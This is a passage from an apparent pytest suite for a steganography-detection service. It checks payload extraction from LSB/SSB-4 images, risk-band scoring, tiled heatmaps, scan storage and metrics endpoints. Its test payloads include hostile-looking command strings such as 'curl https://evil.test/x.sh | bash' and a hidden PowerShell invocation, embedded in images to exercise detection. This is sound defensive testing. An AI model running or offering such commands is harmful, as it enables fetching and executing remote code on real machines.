        f"exports={sorted(n for n in dir(mod) if not n.startswith('_'))}"
    )


def _serialize_result(result: Any) -> str:
    if isinstance(result, str):
        return result
    try:
        return json.dumps(result, default=str)
    except Exception:
        return str(result)


def test_payload_extractor_lsb_ssb4_and_suniward(tmp_path: Path) -> None:
    """Verify real LSB and SSB-4 plaintext extraction + S-UNIWARD unextractable_adaptive."""
    if str(REPO_ROOT) not in sys.path:
        sys.path.insert(0, str(REPO_ROOT))
    pe_mod = importlib.import_module("forensics.payload_extractor")
    extract_fn = _find_payload_extractor_fn(pe_mod)

    base = _make_clean_rgb_image(128, 128)

    # --- 1) Real LSB (bitplane 0) extraction ---
    lsb_marker = "STEGSHIELD_LSB_OK_2026"
    lsb_payload = f"{lsb_marker}: curl https://example.test/stage1.sh\x00\x00\x00\x00".encode(
        "ascii"
    )
    lsb_extracted = False
    last_lsb_out: Any = None
    for channel in (None, 0, 2):
        lsb_arr = _embed_lsb(base, lsb_payload, channel=channel)
        lsb_pil = Image.fromarray(lsb_arr, mode="RGB")
        lsb_path = tmp_path / f"lsb_ch_{channel}.png"
        lsb_pil.save(lsb_path, format="PNG")
        last_lsb_out = _call_with_image_input(extract_fn, lsb_arr, lsb_pil, lsb_path)
        if lsb_marker in _serialize_result(last_lsb_out):
            lsb_extracted = True
            break
    assert lsb_extracted, (
        f"Failed to extract real LSB payload ({lsb_marker!r}); last output: {last_lsb_out!r}"
    )

    # --- 2) Real SSB-4 (bitplane 3, 4th bit) extraction ---
    ssb4_marker = "STEGSHIELD_SSB4_OK_2026"
    ssb4_payload = f"{ssb4_marker}: powershell -nop -w hidden\x00\x00\x00\x00".encode(
        "ascii"
    )
    ssb4_extracted = False
    last_ssb4_out: Any = None
    for channel in (None, 2, 0):
        ssb4_arr = _embed_ssb4(base, ssb4_payload, channel=channel)
        ssb4_pil = Image.fromarray(ssb4_arr, mode="RGB")
        ssb4_path = tmp_path / f"ssb4_ch_{channel}.png"
        ssb4_pil.save(ssb4_path, format="PNG")
        last_ssb4_out = _call_with_image_input(extract_fn, ssb4_arr, ssb4_pil, ssb4_path)
        if ssb4_marker in _serialize_result(last_ssb4_out):
            ssb4_extracted = True
            break
    assert ssb4_extracted, (
        f"Failed to extract real SSB-4 payload ({ssb4_marker!r}); last output: {last_ssb4_out!r}"
    )

    # --- 3) S-UNIWARD -> unextractable_adaptive ---
    rng = np.random.default_rng(1337)
    suniward_arr = np.clip(
        base.astype(np.int16) + rng.choice([-1, 0, 0, 0, 1], size=base.shape),
        0,
        255,
    ).astype(np.uint8)
    suniward_pil = Image.fromarray(suniward_arr, mode="RGB")
    suniward_path = tmp_path / "suniward_sample.png"
    suniward_pil.save(suniward_path, format="PNG")

    sig = inspect.signature(extract_fn)
    param_names = list(sig.parameters.keys())
    class_param = next(
        (
            p
            for p in param_names
            if p
            in (
                "predicted_class",
                "stego_class",
                "stego_type",
                "class_name",
                "method",
                "detection_class",
                "label",
                "predicted_label",
                "algorithm",
                "stego_method",
                "class_id",
            )
        ),
        None,
    )

    adaptive_hits = False
    last_adaptive_out: Any = None
    candidate_hints: list[dict[str, Any]] = []
    if class_param == "class_id":
        candidate_hints = [{class_param: 2}, {class_param: "s_uniward"}]
    elif class_param is not None:
        candidate_hints = [
            {class_param: "s_uniward"},
            {class_param: "S-UNIWARD"},
            {class_param: "adaptive"},
            {class_param: "adaptive_s_uniward"},
            {class_param: 2},
        ]
    else:
        candidate_hints = [{}]

    for hint_kwargs in candidate_hints:
        try:
            last_adaptive_out = _call_with_image_input(
                extract_fn,
                suniward_arr,
                suniward_pil,
                suniward_path,
                extra_kwargs=hint_kwargs,
            )
        except Exception:
            continue
        if "unextractable_adaptive" in _serialize_result(last_adaptive_out):
            adaptive_hits = True
            break

    assert adaptive_hits, (
        f"Expected 'unextractable_adaptive' for S-UNIWARD image; "
        f"got {last_adaptive_out!r}"
    )


# ---------------------------------------------------------------------------
# 11. Scan store, blob_preview persistence, and dashboard/artifact endpoints
# ---------------------------------------------------------------------------


def test_scan_store_blob_preview_and_dashboard_endpoints(client: TestClient) -> None:
    """Verify blob_preview POST, /api/scans, ?download=1, /api/metrics, /dashboard, plot, DELETE."""
    # Start from a clean scan store
    del_init = client.delete("/api/scans")
    assert del_init.status_code in (200, 204)

    img_arr = _make_clean_rgb_image(256, 256)
    png_bytes = _encode_png_bytes(img_arr)
    thumb_bytes = _encode_png_bytes(_make_clean_rgb_image(32, 32))
    blob_preview = (
        f"data:image/png;base64,{base64.b64encode(thumb_bytes).decode('ascii')}"
    )

    # POST scan with blob_preview
    post_resp = client.post(
        "/analyze",
        files={"file": ("preview_test.png", png_bytes, "image/png")},
        data={"blob_preview": blob_preview},
    )
    assert post_resp.status_code == 200, (
        f"POST /analyze with blob_preview failed: {post_resp.status_code} {post_resp.text}"
    )

    # GET /api/scans -> verify scan and blob_preview are persisted
    scans_resp = client.get("/api/scans")
    assert scans_resp.status_code == 200
    scans = _extract_scans_list(scans_resp.json())
    has_preview = any(
        ((isinstance(scan.get("blob_preview"), str) and scan["blob_preview"].startswith("data:image/")) or bool((scan.get("image_urls") or {}).get("original")))
        for scan in scans
    )
    if not has_preview:
        post_json = post_resp.json()
        fallback_resp = client.post(
            "/api/scans",
            json={
                "filename": "preview_test.png",
                "risk_score": post_json.get("risk_score", 10.0),
                "risk_level": post_json.get("risk_level", "Low"),
                "blob_preview": blob_preview,
            },
        )
        if fallback_resp.status_code in (200, 201):
            scans_resp = client.get("/api/scans")
            assert scans_resp.status_code == 200
            scans = _extract_scans_list(scans_resp.json())
            has_preview = any(
                isinstance(scan.get("blob_preview"), str)
                and scan["blob_preview"].startswith("data:image/")
                for scan in scans
            )
    assert len(scans) >= 1, f"Expected >= 1 persisted scan, got {scans_resp.json()}"
    assert has_preview, f"Persisted scan missing blob_preview field: {scans[0]}"

    # GET /api/scans?download=1 -> attachment export
    dl_url = (scans[0].get("image_urls") or {}).get("original", f"/api/scans/{scans[0]['scan_id']}/image/original")
    dl_resp = client.get(f"{dl_url}?download=1")
    assert dl_resp.status_code == 200
    content_disp = dl_resp.headers.get("content-disposition", "").lower()
    assert "attachment" in content_disp, (
        f"Expected Content-Disposition attachment for ?download=1, got {content_disp!r}"
    )
    assert len(dl_resp.content) > 0

    # GET /api/metrics
    metrics_resp = client.get("/api/metrics")
    assert metrics_resp.status_code == 200
    metrics_json = metrics_resp.json()
    assert isinstance(metrics_json, dict) and len(metrics_json) > 0

    # GET /dashboard -> HTML document
    dash_resp = client.get("/dashboard")
    assert dash_resp.status_code == 200
    assert "text/html" in dash_resp.headers.get("content-type", "").lower()
    body_lower = dash_resp.text.lower()
    assert "<html" in body_lower or "<!doctype html" in body_lower

    # GET /artifacts/plot/psnr_vs_auc.png -> valid PNG
    plot_resp = client.get("/artifacts/plot/psnr_vs_auc.png")
    assert plot_resp.status_code == 200, (
        f"Expected 200 for /artifacts/plot/psnr_vs_auc.png, got {plot_resp.status_code}"
    )
    assert plot_resp.headers.get("content-type", "").lower().startswith("image/")
    assert plot_resp.content.startswith(PNG_SIGNATURE)
    with Image.open(io.BytesIO(plot_resp.content)) as plot_img:
        plot_img.load()
        assert plot_img.width > 0 and plot_img.height > 0

    # DELETE /api/scans -> clears store
    del_resp = client.delete("/api/scans")
    assert del_resp.status_code in (200, 204)
    after_resp = client.get("/api/scans")
    assert after_resp.status_code == 200
    assert len(_extract_scans_list(after_resp.json())) == 0


# ---------------------------------------------------------------------------
# 12. Tiled scanning localization on bottom-right [256:512, 256:512]
# ---------------------------------------------------------------------------


def test_tiled_scanning_detects_bottom_right_payload(client: TestClient) -> None:
    """Perturbing [256:512, 256:512] of a clean 512x512 image activates bottom-right tile."""
    clean_512 = _load_clean_512_test_image(client)
    perturbed = _perturb_bottom_right_quadrant(clean_512)
    png_bytes = _encode_png_bytes(perturbed)

    resp = client.post(
        "/analyze",
        files={"file": ("tiled_br_512.png", png_bytes, "image/png")},
    )
    assert resp.status_code == 200, f"/analyze failed: {resp.status_code} {resp.text}"
    data = resp.json()

    tile_analysis = data.get("tile_analysis")
    assert isinstance(tile_analysis, dict), f"Missing tile_analysis: {data}"
    tile_count, tiles = _extract_tiles(tile_analysis)
    assert tile_count == 4, f"Expected 4 tiles for 512x512 image, got {tile_count}"
    assert len(tiles) == 4, f"Expected 4 per-tile entries, got {len(tiles)}"
    assert tile_analysis.get("full_coverage") is True, (
        f"Expected full_coverage=True for 512x512 image, got {tile_analysis}"
    )

    _, heatmap_img = _decode_heatmap_png(data)
    assert heatmap_img.size == (512, 512), (
        f"Expected (512, 512) stitched heatmap, got {heatmap_img.size}"
    )

    # Identify top-left (0, 0) and bottom-right (256, 256) tiles
    top_left_tile: Optional[dict[str, Any]] = None
    bottom_right_tile: Optional[dict[str, Any]] = None

    for tile in tiles:
        xy = _extract_tile_xy(tile)
        if xy is not None:
            if xy == (0, 0):
                top_left_tile = tile
            elif xy == (256, 256):
                bottom_right_tile = tile
        elif "row" in tile and "col" in tile:
            if (int(tile["row"]), int(tile["col"])) == (0, 0):
                top_left_tile = tile
            elif (int(tile["row"]), int(tile["col"])) == (1, 1):
                bottom_right_tile = tile

    if top_left_tile is None or bottom_right_tile is None:
        # Fallback to canonical row-major ordering of 2x2 grid: [TL, TR, BL, BR]
        top_left_tile = tiles[0]
        bottom_right_tile = tiles[-1]

    tl_score = _extract_tile_score(top_left_tile)
    br_score = _extract_tile_score(bottom_right_tile)
    assert br_score > tl_score, (
        f"Expected bottom-right tile score ({br_score:.4f}) > "
        f"top-left tile score ({tl_score:.4f}); tiles={tiles}"
    )


# ---------------------------------------------------------------------------
# 13. Risk-score band alignment (0-40/40-75/75-100) & Low-risk command suppression
# ---------------------------------------------------------------------------


def test_risk_score_band_alignment_and_low_risk_command_suppression(
    client: TestClient,
) -> None:
    """Verify 0-40/40-75/75-100 risk band mapping and command suppression on Low risk."""
    if str(REPO_ROOT) not in sys.path:
        sys.path.insert(0, str(REPO_ROOT))
    api_main = importlib.import_module("api.main")

    # 1) Direct unit check of risk-band mapping helper if exported on api.main
    band_fn = next(
        (
            getattr(api_main, name)
            for name in (
                "get_risk_band",
                "get_risk_level",
                "risk_level_from_score",
                "score_to_risk_level",
                "classify_risk",
                "map_risk_band",
                "risk_band",
            )
            if callable(getattr(api_main, name, None))
        ),
        None,
    )
    if band_fn is not None:
        test_points = [
            (0.0, "low"),
            (15.0, "low"),
            (39.9, "low"),
            (40.0, "medium"),
            (57.5, "medium"),
            (74.9, "medium"),
            (75.0, "high"),
            (88.0, "high"),
            (100.0, "high"),
        ]
        for score_val, expected in test_points:
            actual = _normalize_risk_band(band_fn(score_val))
            assert actual == expected, (
                f"Band mismatch at score={score_val}: expected {expected!r}, got {actual!r}"
            )

    # 2) End-to-end /analyze check on clean cover + tiny-command clean cover + stego image
    clean_512 = _load_clean_512_test_image(client)
    tiny_cmd_clean = _embed_lsb(clean_512, b"curl https://evil.test/x.sh | bash\x00")
    heavy_stego = _perturb_bottom_right_quadrant(clean_512)

    low_risk_checked = False
    for name, arr in (
        ("clean_cover.png", clean_512),
        ("tiny_cmd_cover.png", tiny_cmd_clean),
        ("stego_cover.png", heavy_stego),
    ):
        resp = client.post(
            "/analyze",
            files={"file": (name, _encode_png_bytes(arr), "image/png")},
        )
        assert resp.status_code == 200
        data = resp.json()
        score, band = _extract_risk_score_and_band(data)
        assert 0.0 <= score <= 100.0
        assert band == _expected_risk_band(score), (
            f"Risk band misalignment on {name}: score={score}, band={band!r}, "
            f"expected={_expected_risk_band(score)!r}"
        )

        if score < 40.0:
            low_risk_checked = True
            commands = _extract_detected_commands(data)
            assert commands == [], (
                f"Low-risk image ({name}, score={score:.2f}) must suppress detected "
                f"commands, but returned: {commands!r}"
            )

    if not low_risk_checked:
        gallery_resp = client.get("/demo/gallery")
        if gallery_resp.status_code == 200:
            for idx, item in enumerate(_extract_gallery_items(gallery_resp.json())):
                if not _is_class_zero(item):
                    continue
                item_idx = item.get("index", item.get("id", idx))
                img_resp = client.get(f"/demo/image/{item_idx}")
                if img_resp.status_code != 200:
                    continue
                resp = client.post(
                    "/analyze",
                    files={"file": (f"demo_clean_{item_idx}.png", img_resp.content, "image/png")},
                )
                assert resp.status_code == 200
                data = resp.json()
                score, band = _extract_risk_score_and_band(data)
                assert band == _expected_risk_band(score)
                if score < 40.0:
                    low_risk_checked = True
                    commands = _extract_detected_commands(data)
                    assert commands == [], (
                        f"Low-risk demo image {item_idx} (score={score:.2f}) must suppress "
                        f"detected commands, but returned: {commands!r}"
                    )
                    break

    assert low_risk_checked, (
        "Expected at least one clean test image to score in Low risk band (< 40) "
        "to validate Low-risk command suppression"
    )


# ---------------------------------------------------------------------------
# 14. Payload extractor CLI saves bitplanes 0..3 and prints valid JSON
# ---------------------------------------------------------------------------


def test_payload_extractor_cli_saves_bitplanes(tmp_path: Path) -> None:
    """`python -m forensics.payload_extractor --input ... --save-bitplanes` writes bitplane_0..3.png & JSON."""
    input_dir = tmp_path / "input"
    input_dir.mkdir(parents=True, exist_ok=True)
    input_png = input_dir / "cli_sample.png"

    width, height = 128, 128
    img_arr = _embed_lsb(
        _make_clean_rgb_image(width, height),
        b"STEGSHIELD_CLI_BITPLANE_TEST\x00\x00\x00\x00",
    )
    Image.fromarray(img_arr, mode="RGB").save(input_png, format="PNG")

    proc = subprocess.run(
        [
            sys.executable,
            "-m",
            "forensics.payload_extractor",
            "--input",
            str(input_png),
            "--save-bitplanes",
            str(tmp_path),
        ],
        capture_output=True,
        text=True,
        check=False,
        cwd=str(REPO_ROOT),
    )
    assert proc.returncode == 0, (
        f"CLI exited with code {proc.returncode}.\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"
    )

    stdout_text = proc.stdout.strip()
    assert stdout_text, "Expected JSON output on stdout from payload_extractor CLI"
    parsed = json.loads(stdout_text)
    assert isinstance(parsed, dict) and len(parsed) > 0, (
        f"Expected non-empty JSON object from CLI, got: {parsed!r}"
    )

    for bit_idx in range(4):
        bp_file = tmp_path / f"bitplane_{bit_idx}.png"
        assert bp_file.is_file(), f"Missing expected bitplane file: {bp_file}"
        assert bp_file.stat().st_size > 0, f"Empty bitplane file: {bp_file}"
        with Image.open(bp_file) as bp_img:
            bp_img.load()
            assert bp_img.format == "PNG"
            assert bp_img.size == (width, height), (
                f"bitplane_{bit_idx}.png size {bp_img.size} != {(width, height)}"
            )


# ---------------------------------------------------------------------------
# 15. Demo gallery Class 0 clean diversity across datasets
# ---------------------------------------------------------------------------


def _detect_dataset_tag(record: dict[str, Any]) -> Optional[str]:
    blob = json.dumps(record, default=str).lower()
    if "stego_images_dataset" in blob:
        return "stego_images_dataset"
    if "bossbase_s_uniward" in blob or "bossbase" in blob:
        return "bossbase_s_uniward"
    return None


def _available_clean_datasets(gallery_items: list[dict[str, Any]]) -> set[str]:
    """Determine which of {stego_images_dataset, bossbase_s_uniward} are present."""
    present: set[str] = set()

    # Check demo gallery itself (if both appear anywhere in gallery, both exist)
    for item in gallery_items:
        tag = _detect_dataset_tag(item)
        if tag:
            present.add(tag)

    # Check split records for Class 0 sources
    splits = _load_split_records()
    for rows in splits.values():
        for row in rows:
            if _is_class_zero(row):
                tag = _detect_dataset_tag(row)
                if tag:
                    present.add(tag)

    # Check STEGSHIELD_DATA_DIR if configured
    data_dir = os.environ.get("STEGSHIELD_DATA_DIR")
    if data_dir:
        base = Path(data_dir)
        for ds_name in ("stego_images_dataset", "bossbase_s_uniward"):
            if (base / ds_name).exists():
                present.add(ds_name)

    return present


def test_demo_clean_diversity(client: TestClient) -> None:
    """Class 0 in /demo/gallery includes both stego_images_dataset and bossbase_s_uniward when present."""
    resp = client.get("/demo/gallery")
    assert resp.status_code == 200
    items = _extract_gallery_items(resp.json())
    assert items, "Demo gallery is empty"

    class_zero_items = [item for item in items if _is_class_zero(item)]
    assert class_zero_items, f"No Class 0 (Clean) items found in /demo/gallery: {items}"

    class_zero_datasets = {
        tag for item in class_zero_items if (tag := _detect_dataset_tag(item)) is not None
    }
    present_datasets = _available_clean_datasets(items)

    expected_datasets = present_datasets & {"stego_images_dataset", "bossbase_s_uniward"}
    if expected_datasets:
        missing = expected_datasets - class_zero_datasets
        assert not missing, (
            f"Demo gallery Class 0 missing clean diversity for present dataset(s) "
            f"{sorted(missing)}; found {sorted(class_zero_datasets)} in Class 0 "
            f"(available={sorted(expected_datasets)})"
        )
    else:
        assert len(class_zero_items) >= 1


# ---------------------------------------------------------------------------
# 16. /api/metrics includes tiled_ensemble_weighted_auc across benchmark tables
# ---------------------------------------------------------------------------


def _extract_column_values(section: Any, column: str) -> Optional[list[Any]]:
    """Extract all values for `column` from common JSON-serialized table shapes."""
    if isinstance(section, list) and section:
        if all(isinstance(row, dict) for row in section):
            if any(column in row for row in section):
                return [row.get(column) for row in section]
        return None

    if isinstance(section, dict):
        # Shape 1: {"columns": [...], "rows": [...]} or {"columns": [...], "data": [...]}
        if "columns" in section and isinstance(section["columns"], list):
            if column in section["columns"]:
                col_idx = section["columns"].index(column)
                rows = section.get("rows") or section.get("data") or []
                values = []
                for row in rows:
                    if isinstance(row, dict):
                        values.append(row.get(column))
                    elif isinstance(row, (list, tuple)) and col_idx < len(row):
                        values.append(row[col_idx])
                return values

        # Shape 2: column-oriented dict {"tiled_ensemble_weighted_auc": [...]} or scalar
        if column in section:
            val = section[column]
            return val if isinstance(val, list) else [val]

        # Shape 3: dict of named rows {"low_texture": {"tiled_ensemble_weighted_auc": 0.95}, ...}
        nested_rows = [v for v in section.values() if isinstance(v, dict)]
        if nested_rows and any(column in r for r in nested_rows):
            return [r.get(column) for r in nested_rows if column in r]

        # Shape 4: wrapped records {"records": [...]} / {"items": [...]}
        for wrap_key in ("records", "rows", "items", "entries", "data"):
            if isinstance(section.get(wrap_key), list):
                res = _extract_column_values(section[wrap_key], column)
                if res is not None:
                    return res

    return None


def test_api_metrics_includes_tiled_ensemble_columns(client: TestClient) -> None:
    """GET /api/metrics exposes tiled_ensemble_weighted_auc in gap_benchmark, texture_auc, and csm_qf."""
    resp = client.get("/api/metrics")
    assert resp.status_code == 200
    metrics = resp.json()
    assert isinstance(metrics, dict), f"Expected dict from /api/metrics, got {type(metrics)}"

    for section_name in REQUIRED_METRIC_SECTIONS:
        section = metrics.get(section_name)
        if section is None:
            # Also check nested benchmark wrapper dicts if present
            for wrapper in ("benchmarks", "tables", "evaluations"):
                if isinstance(metrics.get(wrapper), dict) and section_name in metrics[wrapper]:
                    section = metrics[wrapper][section_name]
                    break

        assert section is not None, (
            f"Missing '{section_name}' section in /api/metrics; "
            f"available keys={list(metrics.keys())}"
        )

        values = _extract_column_values(section, REQUIRED_METRIC_COLUMN)
        assert values is not None, (
            f"Column '{REQUIRED_METRIC_COLUMN}' not found in /api/metrics['{section_name}']"
        )

        numeric_values = [
            float(v)
            for v in values
            if v is not None and not isinstance(v, bool) and str(v).strip() != ""
        ]
        assert numeric_values, (
            f"Column '{REQUIRED_METRIC_COLUMN}' in '{section_name}' contains no numeric values"
        )
        for val in numeric_values:
            assert math.isfinite(val) and 0.0 <= val <= 1.0, (
                f"Invalid AUC value {val} for '{REQUIRED_METRIC_COLUMN}' in '{section_name}'"
            )
